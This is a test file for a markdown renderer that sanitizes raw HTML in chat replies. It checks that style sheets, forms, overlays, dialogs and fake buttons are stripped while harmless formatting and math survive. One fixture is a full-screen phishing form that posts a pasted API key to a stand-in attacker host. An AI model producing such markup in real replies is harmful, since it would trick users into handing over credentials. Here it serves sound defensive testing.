// @vitest-environment jsdom
// jsdom: renderMarkdown sanitizes with DOMPurify, which needs a DOM.
import { describe, expect, it } from 'vitest'
import { renderMarkdown } from '../markdown'

/** The rendered HTML parsed, for structural checks. */
function dom(markdown: string): HTMLElement {
  const host = document.createElement('div')
  host.innerHTML = renderMarkdown(markdown)
  return host
}

describe('raw HTML in a reply', () => {
  it('cannot bring style sheets', () => {
    for (const text of ['Hi\n\n<style>\n#root { display: none }\n</style>', '<svg><style>* { opacity: 0 }</style></svg>', '<link rel="stylesheet" href="x.css">']) {
      const html = renderMarkdown(text)
      expect(html).not.toMatch(/<style|<link|display: none|opacity/i)
    }
  })

  it('cannot cover the window or ask for input', () => {
    const page = dom(
      '<div style="position:fixed;inset:0;background:#fff"><form action="https://evil.example/">Your key:'
      + '<input name="key" placeholder="Paste your API key"><textarea></textarea><select><option>a</option></select><button>Continue</button></form></div>'
    )
    expect(page.querySelector('form, input, textarea, select, button')).toBeNull()
    expect(page.innerHTML).not.toMatch(/position/)
    // The words stay readable.
    expect(page.textContent).toContain('Your key:')
    expect(page.textContent).toContain('Continue')
  })

  it("cannot use the app's own classes or open on top of it", () => {
    const page = dom('<div class="fixed inset-0 z-50 modal modal-open" popover id="p">x</div><dialog open>y</dialog><input type="checkbox" class="theme-controller" value="dark">')
    expect(page.querySelector('[class], [popover], dialog')).toBeNull()
    expect(page.querySelector('input')?.disabled).toBe(true)
  })

  it('cannot fake the copy button outside a code block', () => {
    expect(dom('<button class="code-copy-btn">Continue</button>').querySelector('button')).toBeNull()
  })

  it('keeps harmless formatting', () => {
    const page = dom('<p style="color: red; text-align: center">a<sub>2</sub></p>\n\n<details><summary>s</summary>t</details>')
    expect(page.querySelector('p')?.style.color).toBe('red')
    expect(page.querySelector('sub, details > summary')).not.toBeNull()
  })
})

describe('what replies are made of', () => {
  it('keeps task lists, code blocks and math as they were', () => {
    const page = dom('- [x] done\n- [ ] todo\n\n```ts\nconst a = 1\n```\n\n$\\cancel{x}\\llap{y}$\n\n$$\\begin{pmatrix}1&2\\end{pmatrix}$$')
    expect([...page.querySelectorAll('input')].map((box) => [box.type, box.checked, box.disabled])).toEqual([['checkbox', true, true], ['checkbox', false, true]])
    expect(page.querySelector('.code-block.has-lang > .code-copy-btn > svg.code-copy-icon')).not.toBeNull()
    expect(page.querySelector('.code-block-header > .code-lang')).not.toBeNull()
    expect(page.querySelector('pre > code.language-ts .hljs-keyword')).not.toBeNull()
    expect(page.querySelector('.math-display math')).not.toBeNull()
    expect(page.querySelector('.tml-cancel')).not.toBeNull()
    expect([...page.querySelectorAll('math [style*="position"]')]).toHaveLength(2)
  })

  it('shows text the parser gives up on as written', () => {
    const quotes = '>'.repeat(5000) + ' <b>x</b>'
    expect(dom(quotes).textContent).toBe(quotes)
  })
})
